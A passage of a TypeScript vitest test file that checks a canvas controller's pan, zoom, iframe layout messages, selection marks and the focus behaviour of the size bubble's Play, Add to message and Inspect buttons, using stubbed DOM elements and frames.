import { readFileSync } from "node:fs";
import { createRequire } from "node:module";
import { afterEach, describe, expect, it, vi } from "vitest";
import type { FolderEntry } from "../main/view";
import { CanvasController, CanvasViewStore, canvasViewFields, initialCanvasState, MEASURE_ANSWER_MS, NO_WIDTH_HEADING, RELOAD_HOLD_MS, RELOAD_SWAP_MS, routeCanvasPublish, viewOnlyChange } from "./CanvasController";
import { areaView, boardToScreen, elementView, FIRST_LAYOUT_TIMEOUT_MS, FIT_INSET, fitFrame, fitWidth, screenToBoard } from "./viewport";
import { unavailableCanvasMessage } from "./quickOpen";
import { SELECTION_LOST } from "./selection";
import { ADD_TO_MESSAGE_OUTSIDE_FRAMES, bubbleAddAvailability, targetAnchor } from "./canvasPicker";
import { CanvasTools } from "./CanvasTools";
import { TooltipContent } from "./components/ui/tooltip";
import { drawnDocument, NOTHING_OPEN, OPEN_SURFACES } from "./drawnTarget.test-support";
import { CANVAS_DRAG_TYPE, cancelPointerChipDrag, canvasDragging, canvasDragOf, endCanvasDrag, pointerChipDragging, registerChipComposer, type ChipComposer } from "./canvasChipDrag";
import { EDGE_PAN_SPEED } from "./edgePan";

afterEach(() => vi.unstubAllGlobals());

it("updates the board synchronously without notifying React during pan", () => {
  vi.stubGlobal("window", new EventTarget());
  const viewport = Object.assign(new EventTarget(), { clientWidth: 800, clientHeight: 600, focus: vi.fn(), getBoundingClientRect: () => ({ x: 0, y: 0, left: 0, top: 0, right: 800, bottom: 600, width: 800, height: 600, toJSON: () => ({}) }) });
  const board = { style: { transform: "", visibility: "" }, hidden: false, prepend: vi.fn() };
  const changed = vi.fn();
  const controller = new CanvasController(viewport, board, { append: vi.fn() }, changed, vi.fn(), fakeLayer(), async () => null, () => () => {});
  controller.wheel({ dx: 10, dy: 20, ctrl: false, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
  expect(board.style.transform).toBe("translate(-10px, -20px) scale(1)");
  expect(changed).not.toHaveBeenCalled();
  controller.dispose();
});

it("notifies React only when the rounded zoom percentage changes", () => {
  vi.stubGlobal("window", new EventTarget());
  const viewport = Object.assign(new EventTarget(), { clientWidth: 800, clientHeight: 600, focus: vi.fn(), getBoundingClientRect: () => ({ x: 0, y: 0, left: 0, top: 0, right: 800, bottom: 600, width: 800, height: 600, toJSON: () => ({}) }) });
  const board = { style: { transform: "", visibility: "" }, hidden: false, prepend: vi.fn() };
  const changed = vi.fn();
  const controller = new CanvasController(viewport, board, { append: vi.fn() }, changed, vi.fn(), fakeLayer(), async () => null, () => () => {});
  const zoom = (dy: number) => controller.wheel({ dx: 0, dy, ctrl: true, meta: false, deltaMode: 0 }, { x: 200, y: 100 });
  zoom(-0.1);
  expect(changed).not.toHaveBeenCalled();
  zoom(-1);
  expect(changed).toHaveBeenCalledTimes(1);
  expect(changed.mock.calls[0]?.[0].zoom).toBe(101);
  zoom(-0.1);
  expect(changed).toHaveBeenCalledTimes(1);
  controller.dispose();
});

describe("zoom to a scale", () => {
  it("lands on the scale and keeps the view center fixed", () => {
    const { controller, changed } = loadedController();
    try {
      const center = { x: 400, y: 300 };
      const before = screenToBoard(controller.currentView(), center);
      controller.zoomTo(0.5);
      expect(controller.currentView().scale).toBe(0.5);
      const after = screenToBoard(controller.currentView(), center);
      expect(after.x).toBeCloseTo(before.x);
      expect(after.y).toBeCloseTo(before.y);
      expect(changed.mock.lastCall?.[0]).toMatchObject({ zoom: 50, scale: 0.5 });
      controller.zoomTo(2);
      expect(changed.mock.lastCall?.[0]).toMatchObject({ zoom: 200, scale: 2 });
    } finally { controller.dispose(); }
  });

  it("does nothing without a rendered board", () => {
    vi.stubGlobal("window", new EventTarget());
    const viewport = Object.assign(new EventTarget(), { clientWidth: 800, clientHeight: 600, focus: vi.fn(), getBoundingClientRect: () => new DOMRect() });
    const board = { style: { transform: "", visibility: "" }, hidden: true, prepend: vi.fn() };
    const controller = new CanvasController(viewport, board, { append: vi.fn() }, vi.fn(), vi.fn(), fakeLayer(), async () => null, () => () => {});
    try {
      controller.zoomTo(2);
      expect(controller.currentView().scale).toBe(1);
    } finally { controller.dispose(); }
  });

  it("publishes the exact scale when a step reaches a zoom limit within the same percent", () => {
    const { controller, changed } = loadedController();
    try {
      controller.zoomTo(0.052);
      expect(changed.mock.lastCall?.[0]).toMatchObject({ zoom: 5, scale: 0.052 });
      changed.mockClear();
      controller.command("zoomOut");
      expect(changed).toHaveBeenCalledOnce();
      expect(changed.mock.lastCall?.[0]).toMatchObject({ zoom: 5, scale: 0.05 });
      controller.zoomTo(3.999);
      changed.mockClear();
      controller.command("zoomIn");
      expect(changed).toHaveBeenCalledOnce();
      expect(changed.mock.lastCall?.[0]).toMatchObject({ zoom: 400, scale: 4 });
    } finally { controller.dispose(); }
  });

  it("starts with an exact scale of 1", () => {
    expect(initialCanvasState().scale).toBe(1);
  });
});

function loadedController() {
  const host = Object.assign(new EventTarget(), { getSelection: (): Selection | null => null });
  vi.stubGlobal("window", host);
  const frame = Object.assign(new EventTarget(), { contentWindow: { postMessage: vi.fn() }, style: {}, setAttribute: vi.fn(), remove: vi.fn(), replaceWith: vi.fn() });
  // Marks and frame labels are plain elements.
  const element = () => Object.assign(new EventTarget(), { className: "", hidden: false, textContent: "", style: {}, append: vi.fn(), prepend: vi.fn(), before: vi.fn(), remove: vi.fn(), setAttribute: vi.fn(), removeAttribute: vi.fn() });
  vi.stubGlobal("document", { createElement: (tag: string) => tag === "iframe" ? frame : element(), createElementNS: element });
  const viewport = Object.assign(new EventTarget(), { clientWidth: 800, clientHeight: 600, focus: vi.fn(), getBoundingClientRect: () => new DOMRect() });
  const board = { style: { transform: "", visibility: "" }, hidden: true, prepend: vi.fn() };
  const changed = vi.fn();
  const controller = new CanvasController(viewport, board, { append: vi.fn() }, changed, vi.fn(), fakeLayer(), async () => null, () => () => {});
  const row = { path: ".doan/canvases/a.html", url: "http://localhost/a.html", width: 600 };
  controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [row] }]);
  controller.openCanvas("/repo", row);
  const layout = { type: "layout", href: row.url, height: 600, viewport: 150, frames: [{ id: "a", title: "A", x: 0, y: 0, width: 100, height: 100 }], truncated: false };
  const receive = (data = layout) => host.dispatchEvent(Object.assign(new Event("message"), { data, origin: "null", source: frame.contentWindow }));
  receive();
  changed.mockClear();
  return { controller, changed, receive, layout, row, board };
}

it("does not notify React for repeated layouts or geometry-only changes", () => {
  const { controller, changed, receive, layout } = loadedController();
  try {
    receive();
    receive({ ...layout, height: 900, frames: [{ ...layout.frames[0]!, y: 80 }] });
    expect(changed).not.toHaveBeenCalled();
    receive({ ...layout, frames: [{ ...layout.frames[0]!, title: "Changed" }] });
    expect(changed).toHaveBeenCalledOnce();
    changed.mockClear();
    receive({ ...layout, truncated: true });
    expect(changed).toHaveBeenCalledOnce();
  } finally { controller.dispose(); }
});

// The drag layer App renders after the overlay.
function fakeLayer() {
  const captured = new Set<number>();
  return Object.assign(new EventTarget(), {
    hidden: false, dataset: {} as Record<string, string>, captured,
    // The controller puts the capture layer right after this element.
    after: vi.fn(),
    setPointerCapture: (id: number) => { captured.add(id); },
    releasePointerCapture: (id: number) => { captured.delete(id); },
    hasPointerCapture: (id: number) => captured.has(id),
  });
}

interface FakeMark {
  className: string;
  hidden: boolean;
  textContent: string;
  style: Record<string, string>;
  children: FakeMark[];
  append(...children: FakeMark[]): void;
  prepend(...children: FakeMark[]): void;
  remove(): void;
  focus(): void;
  closest(selector: string): FakeMark | null;
  readonly isConnected: boolean;
  // The pointers a fake element holds (the capture layer's drag).
  captured?: Set<number>;
  // Frame labels: the layer puts later marks before itself, and a label drags natively.
  before?(...nodes: FakeMark[]): void;
  draggable?: boolean;
  getAttribute?(key: string): string | null;
  dispatchEvent?(event: Event): boolean;
}

// Each load gets its own iframe (and window) so messages can be sent from the
// old or the new document.
// frameLabels: the switch App passes on from preferences; null is before App has read them.
function selectionHarness({ frameLabels = true }: { frameLabels?: boolean | null } = {}) {
  const host = Object.assign(new EventTarget(), { getSelection: (): Selection | null => null });
  vi.stubGlobal("window", host);
  // Node has no animation frames; the queue runs only when a test asks for the next frame.
  const animationFrames: FrameRequestCallback[] = [];
  vi.stubGlobal("requestAnimationFrame", (callback: FrameRequestCallback) => animationFrames.push(callback));
  // A cancelled frame still runs here; the code under test drops a stale one itself.
  vi.stubGlobal("cancelAnimationFrame", () => {});
  const nextFrame = () => { for (const callback of animationFrames.splice(0)) callback(0); };
  type FakeFrame = EventTarget & { contentWindow: { postMessage: ReturnType<typeof vi.fn> }; style: Record<string, string>; inert: boolean; className: string; remove: ReturnType<typeof vi.fn> };
  const frames: FakeFrame[] = [];
  // The iframes in the board, first child first, as prepend, replaceWith and remove leave them.
  const boardFrames: FakeFrame[] = [];
  const unboard = (frame: FakeFrame) => { const at = boardFrames.indexOf(frame); if (at >= 0) boardFrames.splice(at, 1); };
  const marks: FakeMark[] = [];
  const parents = new WeakMap<FakeMark, FakeMark>();
  const detach = (child: FakeMark) => {
    const parent = parents.get(child);
    if (!parent) return;
    parent.children.splice(parent.children.indexOf(child), 1);
    parents.delete(child);
  };
  // The hand tool reads which element has focus and whether the app window has it;
  // the root element carries the capture snapshot's attribute.
  const rootAttributes = new Map<string, string>();
  const removed = new WeakSet<FakeMark>();
  const doc = {
    activeElement: null as unknown,
    hasFocus: () => true,
    // The follow check queries this for a menu or dialog over the canvas page.
    querySelector: () => null,
    // Nothing of the app under main's cursor point, so no test asks for a hover under a resting pointer unless it says so.
    elementFromPoint: (): unknown => null,
    // The app's document: an event dispatched on it bubbles to the window, as in the browser.
    dispatchEvent: (event: Event) => { if (event.bubbles) host.dispatchEvent(event); return !event.defaultPrevented; },
    documentElement: { setAttribute: (name: string, value: string) => { rootAttributes.set(name, value); }, removeAttribute: (name: string) => { rootAttributes.delete(name); }, hasAttribute: (name: string) => rootAttributes.has(name) },
    createElementNS: (_namespace: string, tag: string): unknown => doc.createElement(tag),
    createElement: (tag: string) => {
      if (tag !== "iframe") {
        const captured = new Set<number>();
        const attributes = new Map<string, string>();
        // Children know their parent, so moving or removing one takes it out of the old parent's list as the DOM does.
        const mark: FakeMark = Object.assign(new EventTarget(), { className: "", hidden: false, textContent: "", style: {}, dataset: {} as Record<string, string>, children: [] as FakeMark[], isConnected: true,
          append: (...children: FakeMark[]) => { for (const child of children) { detach(child); removed.delete(child); } for (const child of children) parents.set(child, mark); mark.children.push(...children); },
          prepend: (...children: FakeMark[]) => { for (const child of children) { detach(child); removed.delete(child); } for (const child of children) parents.set(child, mark); mark.children.unshift(...children); },
          setAttribute: vi.fn((key: string, value: string) => attributes.set(key, value)), removeAttribute: vi.fn((key: string) => attributes.delete(key)), getAttribute: (key: string) => attributes.get(key) ?? null,
          closest: (selector: string) => {
            if (selector === "[hidden]") { for (let node: FakeMark | undefined = mark; node; node = parents.get(node)) if (node.hidden) return node; return null; }
            return selector === "[data-bubble-action]" && attributes.has("data-bubble-action") ? mark : null;
          },
          remove: vi.fn(() => { detach(mark); removed.add(mark); }), focus: vi.fn(() => { doc.activeElement = mark; }),
          // The frame label layer sits in the overlay; marks it puts before itself reach the overlay too.
          before: vi.fn((...nodes: FakeMark[]) => { overlay.append(...nodes); }), draggable: false,
          captured, setPointerCapture: (id: number) => { captured.add(id); }, releasePointerCapture: (id: number) => { captured.delete(id); }, hasPointerCapture: (id: number) => captured.has(id) });

        // Removed marks are out of the page until put back; top-level marks sit in the overlay.
        Object.defineProperty(mark, "isConnected", { configurable: true, get: () => { for (let node: FakeMark | undefined = mark; node; node = parents.get(node)) if (removed.has(node)) return false; return true; } });
        marks.push(mark);
        return mark;
      }
      const frame: FakeFrame = Object.assign(new EventTarget(), { contentWindow: { postMessage: vi.fn() }, style: {}, inert: false, className: "", setAttribute: vi.fn(),
        remove: vi.fn(() => unboard(frame)),
        replaceWith: vi.fn((next: FakeFrame) => { const at = boardFrames.indexOf(frame); if (at >= 0) { unboard(next); boardFrames.splice(boardFrames.indexOf(frame), 1, next); } }) });
      frames.push(frame);
      return frame;
    },
  };
  vi.stubGlobal("document", doc);
  vi.stubGlobal("KeyboardEvent", class extends Event { key: string; constructor(type: string, init: KeyboardEventInit = {}) { super(type, init); this.key = init.key ?? ""; } });
  const viewport = Object.assign(new EventTarget(), { nodeType: 1, clientWidth: 800, clientHeight: 600, focus: vi.fn(), getBoundingClientRect: () => ({ left: 0, top: 0, right: 800, bottom: 600, x: 0, y: 0, width: 800, height: 600 }) as DOMRect });
  const board = { style: { transform: "", visibility: "" }, hidden: true, prepend: vi.fn((...nodes: unknown[]) => { for (const node of nodes as FakeFrame[]) if (frames.includes(node)) { unboard(node); boardFrames.unshift(node); } }) };
  const overlay = { append: vi.fn() };
  const changed = vi.fn();
  const send = vi.fn();
  const layer = fakeLayer();
  // Where main says the OS cursor is, in the window's content coordinates; the viewport spans 0,0 to 800,600.
  const cursor = { at: { x: 400, y: 300 } as { x: number; y: number } | null };
  const pointer = vi.fn(async () => cursor.at);
  // Main's report of the canvas iframes' committed URLs; `layout` below reports its href first, as a real navigation does.
  let reportFrames: (urls: readonly string[]) => void = () => {};
  const controller = new CanvasController(viewport, board, overlay, changed, send, layer, pointer, listener => { reportFrames = listener; return () => { reportFrames = () => {}; }; });
  if (frameLabels !== null) controller.setFrameLabels(frameLabels);
  const row = { path: ".doan/canvases/a.html", id: "a", url: "http://localhost/t/k/f/.doan/canvases/a.html", width: 600 };
  const other = { ...row, path: ".doan/canvases/b.html", id: "b", url: "http://localhost/t/k/f/.doan/canvases/b.html" };
  controller.updateEntries([{ path: "/repo", kind: "list", servedRev: 0, canvases: [row, other] }]);
  controller.openCanvas("/repo", row);
  const current = () => frames.at(-1)!;
  const receive = (data: Record<string, unknown>, frame = current()) => host.dispatchEvent(Object.assign(new Event("message"), { data: { href: row.url, viewport: 150, ...data }, origin: "null", source: frame.contentWindow }));
  const layout = (over: Record<string, unknown> = {}) => { reportFrames([String(over.href ?? row.url)]); receive({ type: "layout", height: 150, frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10 }, { id: "hero", x: 0, y: 20, width: 10, height: 10 }], truncated: false, ...over }); };
  const target = { rect: { x: 10, y: 20, width: 60, height: 18 }, tag: "span", frame: { id: "hero" }, frameIndex: 1, element: { doanId: "cta", selector: '[data-doan-id="cta"]', html: "<span>x</span>" }, path: [{ label: "cta", selector: '[data-doan-id="cta"]', doanId: "cta" }] };
  // `target` stands for the one-item `targets` list; null for the empty one.
  const select = (seq: number, { target: one = target, ...rest }: Record<string, unknown> = {}) => receive({ type: "select", seq, targets: one === null ? [] : [one], ...rest });
  const key = (name: string) => host.dispatchEvent(Object.assign(new Event("keydown"), { key: name }));
  // Frame labels share the hover and selected class names; they have their own helpers.
  const markOf = (kind: string) => marks.find((mark) => mark.className.split(" ").includes(kind) && !mark.className.startsWith("frame-label"));
  const state = () => changed.mock.lastCall?.[0];
  layout();
  return { controller, changed, send, frames, boardFrames, current, receive, layout, select, key, markOf, state, row, other, target, overlay, host, viewport, board, layer, doc, cursor, pointer, marks, nextFrame, reportFrames: (urls: readonly string[]) => reportFrames(urls) };
}

// The canvas's answer to Esc's step past the outermost frame: a clear at the step's seq.
function stepAnswer(h: { current: () => { contentWindow: { postMessage: ReturnType<typeof vi.fn> } }; receive: (data: Record<string, unknown>) => void }, over: Record<string, unknown> = {}) {
  const step = h.current().contentWindow.postMessage.mock.calls.map(c => c[0] as Record<string, unknown>).filter(m => m.type === "select-parent").at(-1);
  h.receive({ type: "clear", seq: step?.seq, answer: "select-parent", ...over });
}

it("binds app-control view writes to the shown canvas document and omits selected HTML from facts", () => {
  const h = selectionHarness(); h.layout({ document: "one" }); h.select(1);
  const before = h.controller.currentView();
  expect(h.controller.controlView({ root: "/repo", path: h.row.path, document: "old" }, { kind: "pan", dx: 12, dy: 8 })).toBe(false);
  expect(h.controller.currentView()).toEqual(before);
  expect(h.controller.controlView({ root: "/other", path: h.row.path, document: "one" }, { kind: "pan", dx: 12, dy: 8 })).toBe(false);
  expect(h.controller.controlView({ root: "/repo", path: h.row.path, document: "one" }, { kind: "pan", dx: 12, dy: 8 })).toBe(true);
  expect(h.controller.currentView()).toEqual({ ...before, x: before.x + 12, y: before.y + 8 });
  expect(JSON.stringify(h.controller.controlFacts())).not.toContain("<span>");
  h.layout({ document: "two" });
  expect(h.controller.controlView({ root: "/repo", path: h.row.path, document: "one" }, { kind: "tool", tool: "hand" })).toBe(false);
  h.controller.dispose();
});

it("cuts app-control selected text at 10,000 units without splitting a surrogate pair", async () => {
  const h = selectionHarness(); h.layout({ document: "doc" });
  try {
    h.receive({ type: "text-range", document: "doc", epoch: 0, dragging: false, rects: [{ x: 10, y: 20, width: 50, height: 18 }], text: `${"a".repeat(9_999)}😀b` });
    for (let i = 0; i < 4; i++) await Promise.resolve();
    const read = h.controller.controlText({ root: "/repo", path: h.row.path, document: "doc" }) as { outcome: string; text: string; truncated: boolean };
    expect(read.outcome).toBe("read");
    expect(read.text).toBe("a".repeat(9_999));
    expect(read.truncated).toBe(true);
  } finally { h.controller.dispose(); }
});

it("reports app-control selection only after the matching answer and rejects a replaced document", async () => {
  const h = selectionHarness(); h.layout({ document: "one" });
  const target = { root: "/repo", path: h.row.path, document: "one" };
  const result = h.controller.controlSelection(target, { kind: "select", anchor: { selector: "#cta" } });
  let settled = false; void result.then(() => { settled = true; }); await Promise.resolve(); expect(settled).toBe(false);
  const command = h.current().contentWindow.postMessage.mock.calls.map(call => call[0] as Record<string, unknown>).filter(message => message.type === "select-anchor").at(-1)!;
  expect(command.controlDocument).toBe("one");
  h.select(Number(command.seq), { answer: "select-anchor" });
  await expect(result).resolves.toMatchObject({ outcome: "selected" });
  const replaced = h.controller.controlSelection(target, { kind: "parent" });
  h.layout({ document: "two" });
  await expect(replaced).resolves.toMatchObject({ outcome: "changed" });
  h.controller.dispose();
});

describe("selection", () => {
  afterEach(() => vi.unstubAllGlobals());

  describe("the size bubble's Play prototype", () => {
    const marked = [{ id: "intro", x: 0, y: 0, width: 10, height: 10, prototype: "390x844" }, { id: "hero", x: 0, y: 20, width: 10, height: 10 }];
    const frameTarget = (id: string) => ({ rect: { x: 0, y: 0, width: 320, height: 180 }, tag: "section", frame: { id }, frameIndex: 0, path: [] });
    const setup = () => {
      const h = selectionHarness();
      const play = { onPlay: vi.fn(), onFocusLost: vi.fn() };
      h.controller.bubblePlay = play;
      h.layout({ frames: marked });
      return { h, play, dims: () => h.markOf("dims")!, button: () => h.marks.find(mark => mark.className.includes("bubble-play")),
        label: () => h.markOf("dims")!.children.find(child => child.className === "")!, host: () => h.markOf("bubble-host")! };
    };

    it("shows before the size label only while the marked frame itself is selected", () => {
      const { h, dims, button, label, host } = setup();
      try {
        h.select(1, { target: frameTarget("intro") });
        expect(dims().className).toBe("dims playable");
        expect(dims().children).toEqual([button(), label(), host()]);
        expect(label().textContent).toBe("320 × 180");
        expect(h.controller.bubblePlayButton()).toBe(button());
        h.select(2, { target: frameTarget("hero") });
        expect(dims().className).toBe("dims");
        expect(dims().children).toEqual([label(), host()]);
        expect(label().textContent).toBe("320 × 180");
        expect(h.controller.bubblePlayButton()).toBeNull();
        h.select(3, { target: { ...h.target, frame: { id: "intro" }, frameIndex: 0 } });
        expect(dims().className).toBe("dims");
        expect(h.controller.bubblePlayButton()).toBeNull();
      } finally { h.controller.dispose(); }
    });

    it("goes during capture mode and comes back when it ends, without a new selection", () => {
      const { h, dims } = setup();
      try {
        h.select(1, { target: frameTarget("intro") });
        expect(h.controller.startCapture()).toBe(true);
        expect(dims().className).toBe("dims");
        expect(h.controller.bubblePlayButton()).toBeNull();
        h.controller.cancelCapture();
        expect(dims().className).toBe("dims playable");
      } finally { h.controller.dispose(); }
    });

    it("goes with the selection when Hand drops it", () => {
      const { h } = setup();
      try {
        h.select(1, { target: frameTarget("intro") });
        h.controller.setTool("hand");
        expect(h.markOf("selected")?.hidden).toBe(true);
        expect(h.controller.bubblePlayButton()).toBeNull();
      } finally { h.controller.dispose(); }
    });

    it("follows the live layout's mark", () => {
      const { h, dims } = setup();
      try {
        h.select(1, { target: frameTarget("intro") });
        h.layout({ frames: [{ ...marked[0]!, prototype: "390" }, marked[1]] });
        expect(dims().className).toBe("dims");
      } finally { h.controller.dispose(); }
    });

    it("plays on click and keeps the press and click from reaching the canvas or the board", () => {
      const { h, play, button } = setup();
      try {
        h.select(1, { target: frameTarget("intro") });
        for (const type of ["pointerdown", "mousedown", "click"]) {
          const event = new Event(type, { bubbles: true });
          (button() as unknown as EventTarget).dispatchEvent(event);
          expect(event.cancelBubble, type).toBe(true);
        }
        expect(play.onPlay).toHaveBeenCalledOnce();
      } finally { h.controller.dispose(); }
    });

    // Intended even when it ends up under the floating tools or past the area's bottom: no flip, no hold.
    it("keeps the bubble below the selection however little room is left under it", () => {
      const { h, dims } = setup();
      const tall = (height: number) => ({ ...frameTarget("intro"), rect: { x: 0, y: 0, width: 320, height } });
      try {
        h.select(1, { target: tall(520) });
        // Drawn at y 80, 520 tall: below it the bubble would span 606.5 to 630.5, past the 600px area.
        expect(h.markOf("selected")?.style).toMatchObject({ top: "80px", height: "520px" });
        expect(dims().className).toBe("dims playable");
        expect(dims().style.top ?? "").toBe("");
        // Taller than the area: no room above or below.
        h.select(2, { target: tall(900) });
        expect(dims().className).toBe("dims playable");
        expect(dims().style.top ?? "").toBe("");
      } finally { h.controller.dispose(); }
    });

    // Add to message is the next control when only Play goes; App's onFocusLost
    // moves focus to the toolbar's Play when the whole bubble goes.
    it("hands focus to Add to message when Play alone goes, to App when the bubble goes, and nowhere when it went unfocused", () => {
      const { h, play, button } = setup();
      const addButton = { focus: vi.fn(() => { h.doc.activeElement = addButton; }), get isConnected() { return h.markOf("bubble-host")?.isConnected ?? false; },
        closest: (selector: string) => h.markOf("bubble-host")?.closest(selector) ?? null };
      h.controller.bubbleAdd = { host: vi.fn(), onAdd: vi.fn(), button: () => addButton as unknown as HTMLElement, onFocusLost: vi.fn() };
      try {
        h.select(1, { target: frameTarget("intro") });
        h.doc.activeElement = button();
        h.select(2, { target: frameTarget("hero") });
        expect(addButton.focus).toHaveBeenCalledOnce();
        expect(play.onFocusLost).not.toHaveBeenCalled();
        h.select(3, { target: frameTarget("intro") });
        h.doc.activeElement = button();
        h.receive({ type: "clear", seq: 4 });
        expect(play.onFocusLost).toHaveBeenCalledOnce();
        expect(h.controller.bubbleAdd.onFocusLost).not.toHaveBeenCalled();
        h.select(5, { target: frameTarget("intro") });
        h.doc.activeElement = null;
        h.select(6, { target: frameTarget("hero") });
        h.receive({ type: "clear", seq: 7 });
        expect(play.onFocusLost).toHaveBeenCalledOnce();
        expect(addButton.focus).toHaveBeenCalledOnce();
      } finally { h.controller.dispose(); }
    });
  });

  // Chromium floors a border to whole device pixels (1.5px is 1px at 1x) but not a margin,
  // so each resolution's margin and bubble distance must match the line width drawn there.
  it("grows the selection box by the line width actually drawn, at 2x and at 1x", () => {
    const css = readFileSync(new URL("./styles.css", import.meta.url), "utf8");
    const rule = (text: string, selector: string) => { const escaped = selector.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"); return text.match(new RegExp(`(?:^|\\n|\\})\\s*${escaped}\\s*\\{([^}]*)\\}`))?.[1] ?? null; };
    const low = css.match(/@media \(resolution < 2dppx\) \{([\s\S]*?)\n\}/)?.[1] ?? "";
    expect(rule(css, ".mark")).toContain("border: 1.5px solid var(--text-accent)");
    expect(rule(css, ".mark:not(.jump-point)")).toContain("margin: -1.5px");
    expect(rule(css, ".dims")).toContain("top: calc(100% + 1.5px + 5px)");
    expect(rule(low, ".mark")).toContain("border-width: 1px");
    expect(rule(low, ".mark:not(.jump-point)")).toContain("margin: -1px");
    expect(rule(low, ".dims")).toContain("top: calc(100% + 1px + 5px)");
    // No above-the-line variant exists.
    expect(css).not.toContain(".dims.above");
  });

  // App portals the button into a host the controller owns, so React keeps its state; the press is the host's
  // native listener because the viewport's listeners would act on it before any React handler.
  describe("the size bubble's Add to message", () => {
    const frameTarget = (id: string) => ({ rect: { x: 0, y: 0, width: 320, height: 180 }, tag: "section", frame: { id }, frameIndex: 0, path: [] });
    const setup = () => {
      const h = selectionHarness();
      // App renders it into the bubble's host, so it is shown and connected as the host is.
      const addButton = { focus: vi.fn(() => { h.doc.activeElement = addButton; }), get isConnected() { return h.markOf("bubble-host")?.isConnected ?? false; },
        closest: (selector: string) => h.markOf("bubble-host")?.closest(selector) ?? null };
      const add = { host: vi.fn(), onAdd: vi.fn(), button: () => addButton as unknown as HTMLElement, onFocusLost: vi.fn(() => { h.doc.activeElement = holder; }) };
      // Where App's onFocusLost puts focus: the toolbar's Picker.
      const holder = { name: "Picker" };
      const play = { onPlay: vi.fn(), onFocusLost: vi.fn() };
      const inspectButton = { focus: vi.fn(() => { h.doc.activeElement = inspectButton; }) };
      const inspect = { onInspect: vi.fn(), restoreFocus: vi.fn(() => inspectButton.focus()), button: () => inspectButton as unknown as HTMLElement, onFocusLost: vi.fn(() => { h.doc.activeElement = holder; }) };
      h.controller.bubbleInspect = inspect;
      h.controller.bubbleAdd = add;
      h.controller.bubblePlay = play;
      h.layout({ frames: [{ id: "intro", x: 0, y: 0, width: 10, height: 10, prototype: "390x844" }, { id: "hero", x: 0, y: 20, width: 10, height: 10 }] });
      const dims = () => h.markOf("dims")!;
      return { h, add, addButton, inspect, inspectButton, holder, play, dims, host: () => h.markOf("bubble-host")!, label: () => dims().children.find(child => child.className === "")!, playButton: () => h.marks.find(mark => mark.className.includes("bubble-play")) };
    };

    it("ends the bubble after the size, hands its host to App once, and keeps the same host as Play comes and goes", () => {
      const { h, add, dims, host, label, playButton } = setup();
      try {
        h.select(1);
        expect(dims().children).toEqual([label(), host()]);
        expect(label().textContent).toBe("60 × 18");
        expect(add.host).toHaveBeenCalledExactlyOnceWith(host());
        const first = host();
        h.select(2, { target: frameTarget("intro") });
        expect(dims().children).toEqual([playButton(), label(), first]);
        h.select(3);
        expect(dims().children).toEqual([label(), first]);
        expect(first.remove).not.toHaveBeenCalled();
        expect(add.host).toHaveBeenCalledOnce();
      } finally { h.controller.dispose(); }
    });

    it("isolates each host button's click and keeps an inspector press from moving focus", () => {
      const { h, add, inspect, play, host } = setup();
      const press = (type: string, action: string | null) => {
        const event = new Event(type, { bubbles: true, cancelable: true });
        Object.defineProperty(event, "target", { value: { closest: () => action ? { getAttribute: () => action } : null } });
        (host() as unknown as EventTarget).dispatchEvent(event);
        return event;
      };
      try {
        h.select(1);
        expect(press("pointerdown", "inspect").cancelBubble).toBe(true);
        expect(press("mousedown", "inspect").defaultPrevented).toBe(true);
        expect(press("click", "inspect").cancelBubble).toBe(true);
        expect(inspect.onInspect).toHaveBeenCalledOnce();
        expect(add.onAdd).not.toHaveBeenCalled();
        expect(play.onPlay).not.toHaveBeenCalled();
        press("click", "add");
        press("click", null);
        expect(add.onAdd).toHaveBeenCalledOnce();
        expect(h.state().selection).not.toBeNull();
        h.receive({ type: "clear", seq: 2 });
        press("click", "inspect");
        press("click", "add");
        expect(inspect.onInspect).toHaveBeenCalledOnce();
        expect(add.onAdd).toHaveBeenCalledOnce();
      } finally { h.controller.dispose(); }
    });

    it.each(["clear", "hand"])("hands inspector focus to the header when %s hides the bubble", cause => {
      const { h, inspect, inspectButton, holder } = setup();
      try {
        h.select(1);
        h.doc.activeElement = inspectButton;
        if (cause === "clear") h.receive({ type: "clear", seq: 2 });
        else h.controller.setTool("hand");
        expect(inspect.onFocusLost).toHaveBeenCalledOnce();
        expect(h.doc.activeElement).toBe(holder);
      } finally { h.controller.dispose(); }
    });

    it("hands focus to App when the bubble goes while Add to message has it, and not otherwise", () => {
      const { h, add, addButton, play } = setup();
      try {
        h.select(1);
        h.doc.activeElement = addButton;
        h.receive({ type: "clear", seq: 2 });
        expect(add.onFocusLost).toHaveBeenCalledOnce();
        expect(play.onFocusLost).not.toHaveBeenCalled();
        h.select(3);
        h.doc.activeElement = null;
        h.receive({ type: "clear", seq: 4 });
        expect(add.onFocusLost).toHaveBeenCalledOnce();
        h.select(5);
        h.doc.activeElement = addButton;
        h.controller.setTool("hand");
        expect(add.onFocusLost).toHaveBeenCalledTimes(2);
      } finally { h.controller.dispose(); }
    });

    it("keeps focus on Add to message while Play comes and goes", () => {
      const { h, add, addButton, play } = setup();
      try {
        h.select(1, { target: frameTarget("intro") });
        h.doc.activeElement = addButton;
        h.select(2, { target: frameTarget("hero") });
        h.select(3, { target: frameTarget("intro") });
        expect(h.doc.activeElement).toBe(addButton);
        expect(add.onFocusLost).not.toHaveBeenCalled();
        expect(play.onFocusLost).not.toHaveBeenCalled();
      } finally { h.controller.dispose(); }
    });

    // A reload hides the bubble and focus waits on the toolbar. ARCHITECTURE §3: that wait ends
    // for good once focus goes anywhere else, even if it comes back.
    it("gives up bringing focus back for good once focus went elsewhere during the reload, even back to the holder", () => {
      const frames = [{ id: "intro", x: 0, y: 0, width: 10, height: 10, prototype: "390x844" }, { id: "hero", x: 0, y: 20, width: 10, height: 10 }];
      for (const which of ["add", "play", "inspect"] as const) {
        const { h, addButton, inspectButton, holder, play, playButton } = setup();
        play.onFocusLost.mockImplementation(() => { h.doc.activeElement = holder; });
        const focusin = (target: unknown) => {
          h.doc.activeElement = target;
          const event = new Event("focusin");
          Object.defineProperty(event, "target", { get: () => target });
          h.host.dispatchEvent(event);
        };
        try {
          const target = which === "play" ? frameTarget("intro") : h.target;
          h.select(1, { target });
          const button = which === "play" ? playButton()! : which === "inspect" ? inspectButton : addButton;
          h.doc.activeElement = button;
          h.controller.command("reload");
          expect(h.doc.activeElement, which).toBe(holder);
          focusin({ name: "sidebar row" });
          focusin(holder);
          h.layout({ frames });
          h.select(1, { target });
